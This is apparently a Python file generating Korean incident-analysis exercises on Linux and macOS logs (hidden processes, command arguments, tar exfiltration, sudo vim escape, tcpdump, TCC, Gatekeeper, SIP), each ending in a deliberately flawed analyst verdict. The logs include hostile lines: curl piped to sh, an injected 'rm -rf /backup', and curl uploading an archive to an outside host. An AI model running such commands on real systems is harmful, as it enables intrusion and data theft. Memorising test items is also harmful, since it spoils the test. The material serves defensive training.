"""Twentieth practical batch: Linux and macOS items EX01-EX08 (visibility, arguments, context, platform controls)."""
T="\n".join

def procfs():
    seen,total=14,187
    return T(["[서버 LX-90의 점검 12/23 15:00]","점검자는 일반 사용자 audit1(그룹 audit1)로 로그인","$ mount | grep /proc","proc on /proc type proc (rw,nosuid,nodev,noexec,relatime,hidepid=2,gid=990)","$ ls -d /proc/[0-9]* | wc -l",str(seen),"보인 프로세스는 모두 audit1의 것이고 이상 없음","","[그 밖의 기록]",f"15:00 모니터링 에이전트(root)가 센 전체 프로세스  {total}개","09:00~09:20 방화벽  LX-90 → 203.0.113.88:443, 60MB. LX-90이 평소 접속하지 않던 주소","서버는 7월 이후 재부팅한 적 없음. auditd는 실행 기록(execve)을 90일 보관","gid 990은 그룹 procadm. 구성원은 root와 monitor","","[점검 보고]","\"/proc을 모두 살펴봤는데 악성 프로세스가 없으므로 이 서버는 깨끗하다.\""]),dict(hidden=total-seen,pct=seen/total*100)

def argv():
    return T(["[서버 LX-14의 실행 기록 12/24. 인자는 하나씩 [ ]로 나눔]","m1  02:11 www-data  부모 apache2  [bash][-c][curl -s http://203.0.113.12/a | sh]        종료 코드 0","m2  04:00 root      부모 cron     [find][/var/log][-name][*.gz][-mtime][+30][-delete]    종료 코드 0. 1년 전부터 매일 실행","m3  10:20 www-data  부모 apache2  [ls][-la][/data; rm -rf /backup]                    종료 코드 2, \"No such file or directory\"","m4  10:26 www-data  부모 apache2  [bash][-c][ls -la /data; rm -rf /backup]              종료 코드 0","","[자료]","- 회사의 로그 보관 기준은 90일. LX-14의 로그는 다른 곳으로 보내지 않음","- m3은 웹의 파일 목록 기능, m4는 같은 웹의 미리보기 기능","","[SIEM 화면]","이 화면은 인자를 빈칸으로 이어 붙여 한 줄로 보여줌","분석가: \"m3과 m4에 rm -rf /backup이 있으니 백업이 두 번 삭제됐습니다. m2는 삭제 명령이라 공격이고, m1은 curl이라 정상 다운로드입니다.\""]),{}

def tar():
    return T(["[tar를 실행한 기록 12/23. 서버 WEB-R]","t1  02:00:00 root      부모 cron               tar czf /backup/etc-1223.tgz /etc","               작업 등록은 1년 전. /backup은 root만 읽을 수 있음","t2  14:22:10 www-data  부모 sh(부모 apache2)     tar czf /tmp/.x.tgz /var/www/config","    14:23:02 www-data  부모 sh                  curl -T /tmp/.x.tgz http://203.0.113.66/","t3  10:05:31 mina      부모 bash(SSH 로그인)      tar xzf release-2.1.tgz","               배포 요청서 DEP-311, 담당 mina, 10:00~11:00","t4  03:00:00 root      부모 cron               tar czf /var/www/html/img/bg.tgz /etc /home","               작업 등록은 12/22 23:51. 변경 요청 없음. /var/www/html은 웹에 공개되는 폴더","    03:04:40 웹 로그    GET /img/bg.tgz 200 38MB  출발지 203.0.113.66","","[분석가의 정리]","\"t1과 t4는 root의 cron 백업이라 정상, t3은 사람이 직접 실행했으니 의심, t2는 임시 파일 정리로 보입니다.\""]),{}

def gtfobins():
    return T(["[취약점 점검 도구의 보고 12/24]","\"GTFOBins에 있는 vim과 tar가 서버 200대에서 발견됨. 심각도 높음. 서버 APP-7에서는 실행되기도 했으므로 공격으로 봐야 함\"","","[서버 자료]","g1  vim과 tar는 서버 200대에 운영체제의 기본 패키지로 설치됨","g2  APP-7의 sudo 설정  oh  ALL=(root) NOPASSWD: /usr/bin/vim /var/www/app.conf","g3  12/22 APP-7의 실행 기록","    11:20:05 oh    sudo vim /var/www/app.conf","    11:21:12 root  부모 vim    /bin/bash","    11:21:40 root  부모 bash   systemctl restart app","    11:21:55 root  bash 종료","","[그 밖의 자료]","- 작업 요청서 CHG-77  12/22 11:00~12:00, 담당 oh, \"app.conf의 시간 제한 값 수정 후 app 재시작\"","- oh의 sudo 설정에는 systemctl이 없음","- vim에는 편집하다가 셸을 여는 기능이 있음"]),{}

def tcpdump():
    return T(["[승인서 NET-52]","12/23 13:00~15:00, 관리자 seol, 서버 LX-20과 LX-21, 목적 \"네트워크 지연 측정\", 도구 tcpdump","","[실행 기록 12/23. 모두 계정 seol, 출발지는 seol의 업무 PC]","v1  13:20 LX-20  sudo tcpdump -i eth0 -c 1000 -w /tmp/t.pcap","v2  13:45 LX-21  sudo tcpdump -i eth0 -A port 80 | grep -i password","v3  14:10 LX-24  sudo tcpdump -i eth0 -w /tmp/u.pcap","v4  14:50 LX-20  sudo tcpdump -i eth0 -w /tmp/l.pcap   17:00에도 실행 중. 파일 크기 9.4GB","","[자료]","- LX-21에는 암호화하지 않는 HTTP(80번)를 쓰는 옛 사내 결재 화면이 있음","- LX-24는 급여 시스템의 서버","","[관제 담당자의 처리]","\"승인된 사람이 승인된 도구를 쓴 것이므로 경보 네 개를 모두 닫고, seol의 tcpdump는 앞으로 경보에서 제외했습니다.\""]),{}

def oslog():
    return T(["[macOS 통합 로그 조회. 사건 12/20, 조회 12/24]","$ log show --info --debug --predicate 'process == \"ShareTool\"' --start \"2026-12-20 09:55:00\" --end \"2026-12-20 10:05:00\"","10:00:03  Default  Upload started file=<private> host=<private>","10:00:09  Default  Upload finished status=0","(Info와 Debug 등급의 기록은 한 줄도 나오지 않음)","","[자료]","- ShareTool은 회사가 허용한 파일 공유 앱. 직원 Mac 300대에 설치됨","- 앱의 개발 문서  파일 이름과 크기는 Info 등급, 재시도 내역은 Debug 등급으로 기록. status=0은 전송 완료","- 이 Mac에는 EDR이 있고 회사 방화벽은 90일 동안 접속 기록을 보관. 둘 다 아직 보지 않음","","[두 사람의 의견]","가 \"파일 이름과 주소를 <private>로 숨겼으니 자료를 빼돌린 것입니다.\"","나 \"파일 이름과 크기의 기록이 없으니 실제로는 아무것도 보내지 않은 것입니다.\""]),{}

def tcc():
    return T(["[Mac의 TCC 상태 12/24. 사용자 lee]","Terminal      전체 디스크 접근 허용(6월에 사용자가 설정)","PhotoMate     문서 폴더 접근 거부(12/20 사용자가 \"허용 안 함\" 선택)","backupd-x     항목 없음. 관리 정책(MDM)에도 없음","","[상황]","r1  11:02 lee가 웹 페이지의 설치 안내에 있던 명령을 Terminal에 붙여 넣음. python3 get.py가 실행돼 ~/Documents를 읽으려 함","r2  11:30 PhotoMate가 ~/Documents를 읽으려 함","r3  12:00 회사의 새 백업 프로그램 backupd-x(LaunchDaemon, root로 실행)가 /Users/lee/Documents를 읽으려 함","           백업 결과  0개, \"Operation not permitted\"","","[두 사람의 의견]","가 \"python3에는 허용 항목이 없으니 r1은 문서를 읽지 못했습니다.\"","나 \"backupd-x는 root라서 못 읽는 파일이 없습니다. 디스크가 고장 난 것 같습니다.\""]),{}

def gatekeeper():
    return T(["[Mac에서 실행된 앱 네 개. 조사일 12/24]","q1  개발자 ID 서명, 공증됨    브라우저로 받음, 격리 속성 있음    12/10 설치, 매일 실행    12/22 Apple이 공증을 취소","q2  임시 서명(개발자 없음)    Terminal의 curl로 받음, 격리 속성 없음    12/21 실행, 경고 없음","q3  개발자 ID 서명, 공증 안 됨    브라우저로 받음, 격리 속성 있음    12/22 사용자가 설정에서 \"그래도 열기\"를 선택","q4  개발자 ID 서명, 공증됨    브라우저로 받음, 격리 속성 있음    12/15 설치, 경고 없음","","[자료]","- q4의 서명은 회사가 계약한 제조사의 것. q1의 서명은 처음 보는 개발자의 것","","[담당자 의견]","\"네 앱 모두 Gatekeeper를 통과해서 실행됐으므로 안전합니다. 공증이 취소된 q1도 설치할 때는 정상이었으니 문제없습니다.\""]),{}

def sip():
    return T(["[Mac 침해 조사. 공격자는 12/20 21:00부터 12/22 09:00까지 root 권한을 가짐]","확인할 변경","c1  /usr/bin/ssh를 악성 파일로 교체","c2  /usr/local/bin/git을 악성 파일로 교체","c3  /Library/LaunchDaemons/com.apple.updated.helper.plist 생성","c4  /System/Library/LaunchDaemons에 plist 추가","c5  /Users/han/Library/LaunchAgents/com.sync.agent.plist 생성","","[자료]","- 12/24 csrutil status 결과는 enabled","- 12/21 02:10에 재시작한 기록이 한 번 있음. 어떤 방식으로 시작했는지는 확인하지 않음","- 개발자 han의 PATH는 /usr/local/bin:/usr/bin:/bin 순서","","[조사 담당자 의견]","\"SIP가 켜져 있으므로 root라도 시스템을 바꿀 수 없습니다. 다섯 가지 모두 불가능하니 재설치 없이 비밀번호만 바꾸겠습니다. com.apple로 시작하는 파일은 Apple의 것이라 제외했습니다.\""]),{}

def build():
    return {"XPL-EX01-002":procfs(),"XPL-EX02-002":argv(),"XPL-EX02-003":tar(),"XPL-EX06-002":gtfobins(),"XPL-EX06-003":tcpdump(),"XPL-EX07-003":oslog(),"XPL-EX08-001":tcc(),"XPL-EX08-002":gatekeeper(),"XPL-EX08-003":sip()}
